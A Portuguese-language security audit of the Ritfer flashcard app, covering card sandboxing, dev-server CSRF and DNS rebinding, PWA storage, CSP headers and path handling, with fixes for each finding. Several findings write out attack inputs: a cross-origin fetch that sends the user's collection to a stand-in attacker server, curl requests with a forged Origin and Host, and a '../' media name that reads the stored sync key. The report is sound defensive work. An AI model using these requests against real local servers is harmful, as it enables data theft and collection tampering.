# 05 — Segurança e privacidade (auditoria r11, 19/12/2026)

## Resumo

O isolamento do cartão funciona: testei um cartão hostil num iframe com o mesmo sandbox e a mesma CSP, no Chromium. Nenhum script rodou, nenhum pedido saiu sozinho e formulário, popup e `_top` ficaram bloqueados. A ponte `/_anki` tem lista de métodos e o retransmissor só fala com `*.ankiweb.net:443` (não é proxy aberto). Não há segredos versionados. O ponto mais exposto é o **servidor de desenvolvimento (27800)**: ele aceita pedidos de qualquer origem e de qualquer `Host`, o que abre CSRF e DNS rebinding (confirmado por teste). Achei também uma **falha de gravação no PWA**: as opções do baralho salvas pela tela do Anki não disparam a gravação no IndexedDB. O resto é defesa em profundidade (CSP do site, `../` nos nomes de mídia do PWA, link no cartão) e o SEGURANCA.md desatualizado.

Contagem: crítico 0, alto 0, médio 2, baixo 6, informativo 1.

## Achados

### 1. Servidor de desenvolvimento aceita qualquer origem e qualquer Host (CSRF e DNS rebinding)
- **Gravidade:** médio.
- **Onde:** `crates/ritfer-core/examples/servidor_dev.rs:37-75` (nenhuma conferência de `Origin`, `Host` nem `Content-Type`). Pelo proxy do Vite (`ui/vite.config.ts:14`) o CSRF também passa, mas o rebinding não, porque o Vite confere o Host.
- **Cenário:** com o servidor no ar, o dono abre uma página maliciosa feita para o Ritfer. A página manda `fetch("http://127.0.0.1:27800/ritfer", {method:"POST", mode:"no-cors", body:'{"m":"entrar","endpoint":"https://atacante/","usuario":"x","senha":"y"}'})`, que é um pedido simples em `text/plain`, sem preflight, e logo depois `{"m":"sincronizar_completa","sentido":"enviar"}`. A coleção inteira sobe para o servidor do atacante. Com `"receber"`, a coleção local é trocada pela do atacante (antes o app faz um backup). Por DNS rebinding na porta 27800, a página também consegue **ler** as respostas (`buscar`, `nota_ler`, `relatorios`).
- **Evidência:** `curl -X POST -H "Origin: https://evil.example" -H "Content-Type: text/plain" --data '{"m":"estado"}' http://127.0.0.1:27800/ritfer` respondeu `{"aberta":true,...}`; com `-H "Host: evil.example"` também respondeu. No 5173, o mesmo POST com Origin falsa passou pelo proxy (200), e o Host falso deu "Blocked request".
- **Realismo:** baixo. Exige o servidor no ar, uma página feita para o Ritfer e, no Chrome 142 ou mais novo, que o dono aceite o aviso de acesso à rede local. O estrago, se acontecer, é grande (vazamento ou troca da coleção).
- **Correção sugerida (15–30 min):** em `servidor_dev.rs`, recusar com 403 quando o `Host` não for `127.0.0.1:27800` ou `localhost:27800`, quando houver um `Origin` fora de `http://127.0.0.1:5173` e `http://localhost:5173` e, em `POST /ritfer`, quando o `Content-Type` não for `application/json` (o navegador só manda esse tipo entre origens depois de um preflight, que o servidor não responde).
- **Confiança:** confirmado por teste (o pedido inofensivo `estado`). A cadeia `entrar` + `completa` foi lida no código (`sync.rs:55-73`, `188-212`).

### 2. PWA: o que as telas do Anki gravam (opções do baralho, FSRS) não é gravado no IndexedDB na hora
- **Gravidade:** médio (perda de dados, fora do tema de segurança, mas achado aqui).
- **Onde:** `ui/src/lib/wasm.ts:113`: `const leitura = SO_LEITURA.has(p.m) || (p.m === "tela_anki" && p.metodo !== "setGraphPreferences");`
- **Cenário:** no iPhone, o dono abre as opções do baralho (tela do Anki, `/deck-options/<id>`), muda os limites ou otimiza o FSRS e salva. O `updateDeckConfigs` é tratado como leitura, e por isso o `persistir()` não roda. A mudança fica só na memória até o próximo pedido que grave ou até o `visibilitychange` para `hidden`. Se o iOS encerrar o app antes de a `syncfs` terminar, a mudança se perde. Se as opções reagendaram cartões com o FSRS, a coleção do IndexedDB fica com o estado anterior.
- **Evidência:** `crates/ritfer-core/src/telas_anki.rs:24-45` libera `update_deck_configs` para as telas, e o comentário em `wasm.ts:112` ("só as preferências dos gráficos gravam") é de antes da tela de opções.
- **Correção sugerida (5 min):** inverter a regra e tratar `tela_anki` como gravação, a não ser que o método seja de leitura (`i18nResources`, `graphs`, `get*`, `compute*`, `evaluate*`, `simulate*`, `latestProgress`). Ou simplesmente gravar depois de todo `updateDeckConfigs` e `setGraphPreferences`.
- **Confiança:** lido no código. Não reproduzi a perda, porque matar o Safari no meio da `syncfs` não dá para reproduzir de forma confiável aqui.

### 3. O site publicado não tem CSP, frame-ancestors nem Permissions-Policy
- **Gravidade:** baixo (defesa em profundidade).
- **Onde:** `casca/cloudflare/pages/_headers` (igual a `ui/dist-pwa/_headers`).
- **Cenário:** hoje não há XSS conhecido: não há `innerHTML`, e o único `{@html}`, em `Fabrica.svelte`, escapa o texto (`fabrica.ts:73`). Se um dia entrar um, nada limita o script: ele lê `ritfer:ia-chave` e `ritfer:tts-chave` no localStorage, o hkey em `/dados/app/sincronizacao.json` e a coleção. Sem `frame-ancestors`, outro site pode pôr o app num iframe. Isso é pouco útil, porque o armazenamento fica particionado e o app abre vazio.
- **Evidência:** `curl -I https://ritfer.retransmissor.workers.dev/` devolve COOP `same-origin`, COEP `require-corp`, CORP `same-origin`, `nosniff` e `Referrer-Policy: no-referrer`, mas nenhum `Content-Security-Policy` nem `Permissions-Policy`. HSTS não é necessário, porque `.dev` já está na lista HSTS dos navegadores.
- **Correção sugerida (1–2 h, com teste no iPhone):** em `_headers`, para `/*`:
  `Content-Security-Policy: default-src 'self'; script-src 'self' 'wasm-unsafe-eval'; worker-src 'self' blob:; style-src 'self' 'unsafe-inline'; img-src 'self' blob: data:; media-src 'self' blob: data:; font-src 'self' data:; connect-src 'self' wss://ritfer-retransmissor.retransmissor.workers.dev https://api.groq.com https://texttospeech.googleapis.com; frame-src 'self'; frame-ancestors 'self'; base-uri 'none'; object-src 'none'; form-action 'none'`
  e `Permissions-Policy: camera=(), geolocation=(), payment=(), usb=(), microphone=(self)` (o microfone fica para o reconhecimento de fala de `voz.ts`). `/anki-web/index.html` tem um `<script>` inline do SvelteKit: ele precisa de um hash na CSP dessa rota, ou de `'unsafe-inline'` só nela. O service worker copia os cabeçalhos da resposta de `/anki-web/` para `/graphs` e `/deck-options/`.
- **Confiança:** confirmado (cabeçalhos lidos com curl). Não testei a CSP proposta.

### 4. PWA: um nome de mídia com `../` lê arquivos fora da pasta de mídia
- **Gravidade:** baixo.
- **Onde:** `ui/src/lib/wasm.ts:160` (`M.FS.readFile(\`${MIDIA}/${nome}\`)`), alimentado por `ui/src/lib/cartao.ts:24-26` (`src` relativo, depois `decodeURIComponent`) e por `sons()` (`[sound:…]`).
- **Cenário:** um baralho baixado traz `<img src="..%2F..%2Fapp%2Fsincronizacao.json">`. O app lê `/dados/app/sincronizacao.json` (o hkey) e cria um blob. Não há canal de saída: o cartão não roda script e a CSP não deixa sair pedido, então o blob fica só na memória. Com vários nomes diferentes apontando para `../collection.anki2`, o cartão faz cópias da coleção inteira na memória, o que pode derrubar a aba no iPhone.
- **Evidência:** no PWA (`127.0.0.1:8788`), `M.FS.readFile('/dados/colecao/collection.media/' + decodeURIComponent('..%2F..%2Fapp%2Fsincronizacao.json'))` devolveu o conteúdo do arquivo de teste. O Tauri (`main.rs`, protocolo `midia`) e o servidor de desenvolvimento recusam `/`, `\` e `..`; o PWA não.
- **Correção sugerida (5 min):** em `urlMidiaWasm`, devolver `""` quando `nome` tiver `/`, `\`, `..`, ou for vazio.
- **Confiança:** confirmado por teste (a resolução do `..` no sistema de arquivos do emscripten). O caminho do cartão até essa função foi lido no código.

### 5. Um link no cartão tira o cartão da tela
- **Gravidade:** baixo (mais UX do que segurança).
- **Onde:** `ui/src/lib/PalcoCartao.svelte:93-99` (sandbox `allow-same-origin`) e `ui/src/lib/cartao.ts:135-141` (CSP sem `base-uri` e `form-action`).
- **Cenário:** um cartão com `<a href="https://site">` (comum em baralhos com a fonte da frase). O toque navega o próprio iframe. No Chromium, com o servidor de desenvolvimento, a página de fora abriu dentro do palco, sem scripts. No PWA, o COEP do app deve bloquear a página e mostrar um erro no lugar do cartão. No Tauri, a CSP da janela (`frame-src`) bloqueia. Phishing pelo palco não funciona, porque o sandbox não deixa enviar formulários.
- **Evidência:** no teste do cartão hostil, só o clique no link gerou pedido (`GET /link`). `target=_blank`, `target=_top`, o formulário, o `ping`, o `meta refresh`, o `preconnect`, o `prefetch`, o `@import`, a fonte, a imagem, o fundo em CSS, o vídeo, o áudio, o `iframe`, o `object` e o script não geraram nenhum pedido (o console registrou 18 bloqueios de CSP ou sandbox).
- **Correção sugerida (20 min):** no `carregou()` do `PalcoCartao`, interceptar o clique em `a[href]` no documento do iframe (o pai já mexe nele): `preventDefault` e abrir fora, com `abrir_link` no Tauri ou `window.open(url, "_blank", "noopener")` no PWA, só para `https:`. E acrescentar `base-uri 'none'; form-action 'none'` à CSP do cartão.
- **Confiança:** confirmado por teste no Chromium headless. O comportamento no Safari do iPhone não foi testado.

### 6. SEGURANCA.md desatualizado
- **Gravidade:** baixo.
- **Onde:** `docs/SEGURANCA.md`.
- **O que mudou:**
  - "O Caddy manda COOP/COEP": quem manda agora é o `_headers` do Cloudflare, que tem também CORP e `Referrer-Policy`.
  - "O retransmissor só conecta ao servidor de sincronização local": agora ele só conecta a `(sync\d*.)?ankiweb.net:443`, pelo SNI (`worker.js:11,64`), e confere a origem (`worker.js:44`).
  - "Permissões: só o núcleo do Tauri e o comando `ritfer`": na verdade há 7 comandos (`ritfer`, `importar_colecao`, `criar_colecao`, `tts_google`, `ia_groq`, `avisar`, `abrir_link`) e os plugins dialog e notification (`main.rs:385`). A capacidade continua só `core:default`, e os plugins não ficam expostos ao JS.
  - "Origem de mídia" no PWA: ela é a origem do app mais `blob:`.
  - Na tabela "O que falta", "Telas do Anki: lista de métodos permitidos" já está feito (`METODOS_TELAS`).
  - Faltam no documento: a chave da Groq (`ia.ts`), que no PWA vai direto do navegador; a voz do Google no PWA, que também sai do navegador e não do Rust; e o servidor de desenvolvimento.
- **Correção sugerida (20 min):** atualizar as seções e a tabela.
- **Confiança:** lido no código.

### 7. Retransmissor sem limite de duração e de volume
- **Gravidade:** baixo.
- **Onde:** `casca/cloudflare/retransmissor/worker.js:40-80`.
- **Cenário:** a conferência do `Origin` só segura navegadores. Um script fora do navegador manda o cabeçalho que quiser e passa a usar o Worker como túnel para o AnkiWeb, gastando a cota grátis do dono. **Não é proxy aberto:** o destino é sempre o host do SNI, que precisa casar com `ankiweb.net`, e a porta é fixa em 443.
- **Realismo:** baixo (nada a ganhar além de gastar a cota).
- **Correção sugerida (15 min, opcional):** fechar a conexão depois de N minutos ou N MB, e fechar logo se o ClientHello não chegar inteiro nos primeiros 16 KB.
- **Confiança:** lido no código.

### 8. `oclusao_criar` aceita `:` no nome (Windows)
- **Gravidade:** baixo (defesa em profundidade).
- **Onde:** `crates/ritfer-core/src/idioma.rs:251` (confere só `/`, `\` e o ponto inicial) e `:305` (`pasta_tmp.join(&nome)`).
- **Cenário:** no Windows, um nome como `C:x.png` faz o `join` trocar o caminho inteiro, e o arquivo temporário vai para a pasta atual do processo na unidade C:. Hoje a interface limpa o nome (`Oclusao.svelte:112`, `[^\w.-]` vira `-`), então só um XSS chegaria aqui.
- **Correção sugerida (5 min):** recusar `:` ou usar um nome temporário fixo (por exemplo, `imagem.<ext>`).
- **Confiança:** lido no código.

### 9. (Informativo) Chaves e hkey guardados em texto puro
- **Onde:** `ritfer:ia-chave` e `ritfer:tts-chave` ficam no localStorage (`ia.ts:16-20`, `vozGoogle.ts:97-99`); o hkey fica em `sincronizacao.json` na pasta de dados (`sync.rs:65-69`: `/dados/app` no PWA e `%APPDATA%\dev.ritfer.app` no Windows).
- **Avaliação:** é o mesmo padrão do Anki do computador. A senha do AnkiWeb nunca é gravada. Nada disso entra na coleção, no `.colpkg` exportado, nos backups nem no AnkiWeb: conferi que `config_gravar` só recebe `ritfer:plano`, `ritfer:botoes` e `ritfer:habito`, e que os backups e o login ficam em `/dados/app`, fora de `/dados/colecao`. No PWA, as telas do Anki rodam na mesma origem, sem sandbox, e têm acesso a tudo isso. São código do próprio Anki e não mostram HTML de baralhos. No Windows daria para usar o Gerenciador de Credenciais (crate `keyring`, 2–4 h); no PWA não há cofre melhor. Recomendo deixar como está e documentar.

## O que está bom

- O cartão roda sem `allow-scripts`, com CSP `default-src 'none'`. O áudio sai do iframe, e não há `postMessage` nem ponte. O teste com 18 vetores confirmou: só um link tocado sai.
- `/_anki` tem lista de métodos no núcleo (`telas_anki.rs:24`), que vale nas três cascas. O service worker só aceita POST da mesma origem, e a página só ouve mensagens do próprio service worker.
- Caminhos: `abrir` e `importar` exigem `permitir_caminhos` (ligado só no wasm); `backup_restaurar`, `lerBackupWasm`, `marcas_gravar` e a mídia no Tauri e no servidor de desenvolvimento validam os nomes. A importação de `.colpkg` passa pelo `filename_is_safe` e pelo `decode_safe_entries` do rslib (zip slip coberto no Anki).
- Retransmissor: lista de hosts por SNI, TLS de ponta a ponta, porta fixa.
- Tauri: a CSP da janela não deixa a interface falar com a rede; Google e Groq saem pelo Rust, com rota fixa e a chave no cabeçalho; `abrir_link` só aceita `https`, sem shell; a capacidade é só `core:default`.
- Nenhum segredo versionado: procurei padrões de chave da Groq, do Google, da OpenAI, da Anthropic, do GitHub e do Slack, chaves privadas e hkey nos 6.018 arquivos e no histórico de 73 commits. Só aparecem credenciais de teste do servidor local (`teste-local`). O `.gitignore` cobre `dados/`, `*.anki2`, `*.colpkg` e `.wrangler/`.
- Sem rastreadores: as únicas saídas para terceiros são a Groq e o Google TTS (com a chave do usuário) e os links do YouGlish e do Forvo.

## O que não consegui verificar

- O sandbox e a CSP do cartão no Safari do iPhone (WebKit): testei só no Chromium headless.
- Se o TLS do núcleo em WebAssembly confere o certificado do AnkiWeb (as raízes do rustls no emscripten). O reqwest só desliga a verificação com `danger_accept_invalid_certs`, que o rslib não usa, mas não testei contra um certificado inválido. Se a verificação estiver desligada, quem controla o retransmissor (o próprio dono) veria o tráfego.
- A importação real de um `.colpkg` malicioso (confiei no código e nos testes do rslib).
- A casca Tauri rodando (a regra proíbe `cargo build`): as conclusões vêm da leitura de `main.rs`, `tauri.conf.json` e `capabilities/`.
- A CSP proposta no achado 3 (precisa de teste no iPhone antes de publicar).
